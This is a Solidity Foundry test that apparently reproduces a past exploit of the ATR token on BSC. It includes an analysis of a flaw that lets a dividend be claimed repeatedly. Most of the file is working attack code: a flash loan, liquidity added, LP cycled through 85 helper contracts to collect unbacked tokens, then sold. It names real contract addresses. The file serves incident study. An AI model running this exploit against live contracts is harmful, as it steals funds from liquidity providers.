// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~3.37K USD (the ATR/USDT pair lost 2,352.30 + 1,026.14 USDT in two transactions of one block; the attacker kept 2,347.85 + 1,021.69 USDT after the flash-loan fees)
// Attacker : https://bscscan.com/address/0x1f336b991620cdaf6463bcd7d653d83d8b1f8d52
// Attack Contract : https://bscscan.com/address/0x2f7f04c4f1e9d995536ebaac1132cdb67eba098b
// Vulnerable Contract : https://bscscan.com/address/0x8f5505762ec93e8f2d86bef8ecdd8fdfe456ac25
// Attack Tx : https://bscscan.com/tx/0x3be10740c2705970c8a7149ed11a58cea6ff8f50eba45237e16ae04bb6df97a7
//             https://bscscan.com/tx/0x98110060c08770deb85161f87c36ce68b2229ba8b47306379de01f88787cb90e

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0x8f5505762ec93e8f2d86bef8ecdd8fdfe456ac25#code (ATR token)
// Victim : https://bscscan.com/address/0x9698556ce748863659aaa7de16f678edea73eddd (ATR/USDT PancakeSwap pair: its other LP holders)

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133221269965521158
//
// ATR (verified) takes 2% of every pair trade into feihongpool and pays it to LP holders. feihong(), called on every
// transfer, closes a round once feihongpool >= _maxfeihong (400,000 ATR): it pushes
// feihongpool / pair.totalSupply() to feihongdetail, and then credits the transfer's sender with
//     feihongdetail[last] * IERC20(pooladdress).balanceOf(sender)
// if userfeihong[sender] is behind the last round. Two things are missing. The LP balance is read at claim time, so LP
// minted after the round was closed is paid for it. And the claim is recorded per address, not per LP token, so the
// same LP is paid again from every fresh address it is moved to (the plain-transfer branch never sets isinclude). The
// credit is written straight into _balances; nothing backs it.
// The attacker buys ATR (its own 2% fee closes a round at the old, small LP supply), adds liquidity, then passes its
// LP through 85 helper contracts; each helper makes a zero-amount transfer, is credited feihongdetail[last] * LP, and
// forwards the ATR and the LP. The attacker sells the credited ATR into the pair, removes its liquidity and sells the
// rest. The pair's other LP holders lose the USDT.
// This is not price manipulation: no price or reserve is read to pay the attacker. A dividend is claimed many times
// and the unbacked tokens are sold.
// The USDT comes from the same PancakeSwap V3 flash loan the attack used (USDT/WBNB 0.01% pool; the attack borrowed
// 44,500 USDT and paid a fee of 4.45). The amounts are set from the pair's reserve: the attack bought with 16,000 USDT
// = 4.0x the pair's 3,995 USDT and added 28,500 USDT of liquidity; here the liquidity is half of the bought ATR at the
// pair's ratio, and the loan is 4x the buy, which covers both (what is not used is repaid). HELPERS is the attack's
// count.
// testExploit: the sequence run twice, as the two attack transactions did.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function mint(address) external returns (uint256);
    function burn(address) external returns (uint256, uint256);
}

interface IATR is IERC20 {
    function get_maxfeihong() external view returns (uint256);
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

// Holds the LP for one zero-amount ATR transfer, which makes ATR credit this address, then returns everything.
contract LpHolder {
    function claim(IERC20 atr, IERC20 lp) external {
        atr.transfer(address(this), 0);
        atr.transfer(msg.sender, atr.balanceOf(address(this)));
        lp.transfer(msg.sender, lp.balanceOf(address(this)));
    }
}

contract ATR_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IATR constant ATR = IATR(0x8F5505762ec93e8F2D86BeF8ecdD8fdFe456ac25);
    IPair constant PAIR = IPair(0x9698556cE748863659aAA7de16f678EDEA73eDdd); // token0 = USDT, token1 = ATR
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // USDT/WBNB 0.01%, token0 = USDT
    uint256 constant BUY_RESERVE_MULTIPLE = 4; // USDT spent on the buy, as a multiple of the pair's USDT reserve
    uint256 constant HELPERS = 85; // addresses the LP is passed through, as in the attack

    function setUp() public {
        vm.createSelectFork("bsc", 139_373_052 - 1);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(ATR), "ATR");
        vm.label(address(PAIR), "ATR/USDT pair");
        vm.label(address(FLASH_POOL), "PancakeV3 USDT/WBNB pool");
    }

    function testExploit() public balanceLog {
        uint256 pairBefore = USDT.balanceOf(address(PAIR));
        int256 first = run();
        int256 second = run();
        emit log_named_decimal_int("attacker net USDT, first run", first, 18);
        emit log_named_decimal_int("attacker net USDT, second run", second, 18);
        emit log_named_decimal_uint("pair USDT before", pairBefore, 18);
        emit log_named_decimal_uint("pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        assertGt(first, 0);
        assertGt(second, 0);
    }

    function run() internal returns (int256 net) {
        uint256 before = USDT.balanceOf(address(this));
        (uint256 r0,,) = PAIR.getReserves();
        FLASH_POOL.flash(address(this), r0 * BUY_RESERVE_MULTIPLE * 4, 0, "");
        net = int256(USDT.balanceOf(address(this))) - int256(before);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL));
        (uint256 r0,,) = PAIR.getReserves();
        uint256 buyUsdt = r0 * BUY_RESERVE_MULTIPLE;
        uint256 loan = buyUsdt * 4;

        // 1. Buy ATR. 2% of the ATR leaving the pair goes to feihongpool, which passes _maxfeihong.
        swapIn(USDT, buyUsdt);

        // 2. Add liquidity with half of the ATR. This transfer closes the dividend round at the LP supply before our
        //    mint: feihongdetail gets feihongpool / totalSupply. Its own 2% fee must stay under _maxfeihong, or the
        //    first helper transfer would close another round worth 0 per LP.
        uint256 lp;
        {
            uint256 atrIn = ATR.balanceOf(address(this)) / 2;
            uint256 cap = ATR.get_maxfeihong() * 50 - 1e18;
            if (atrIn > cap) atrIn = cap;
            ATR.transfer(address(PAIR), atrIn); // the pair receives 90%
            (uint256 u, uint256 a,) = PAIR.getReserves();
            uint256 usdtIn = (ATR.balanceOf(address(PAIR)) - a) * u / a;
            USDT.transfer(address(PAIR), usdtIn);
            lp = PAIR.mint(address(this));
        }
        emit log_named_decimal_uint("LP minted", lp, 18);

        // 3. Pass the LP through fresh addresses. Each is credited feihongdetail[last] * lp ATR.
        uint256 atrBefore = ATR.balanceOf(address(this));
        for (uint256 i = 0; i < HELPERS; i++) {
            LpHolder h = new LpHolder();
            PAIR.transfer(address(h), lp);
            h.claim(ATR, PAIR);
        }
        emit log_named_decimal_uint("ATR credited to the helpers", ATR.balanceOf(address(this)) - atrBefore, 18);

        // 4. Sell the ATR, remove the liquidity, sell the ATR that comes back.
        swapIn(ATR, ATR.balanceOf(address(this)));
        PAIR.transfer(address(PAIR), lp);
        PAIR.burn(address(this));
        swapIn(ATR, ATR.balanceOf(address(this)));

        USDT.transfer(address(FLASH_POOL), loan + fee0);
    }

    // Swaps `amount` of `tokenIn` for the other token directly on the pair; ATR arrives at the pair less its fee.
    function swapIn(IERC20 tokenIn, uint256 amount) internal {
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        tokenIn.transfer(address(PAIR), amount);
        if (address(tokenIn) == address(USDT)) {
            uint256 inAmt = USDT.balanceOf(address(PAIR)) - r0;
            PAIR.swap(0, inAmt * 9975 * r1 / (r0 * 10000 + inAmt * 9975), address(this), "");
        } else {
            uint256 inAmt = ATR.balanceOf(address(PAIR)) - r1;
            PAIR.swap(inAmt * 9975 * r0 / (r1 * 10000 + inAmt * 9975), 0, address(this), "");
        }
    }
}
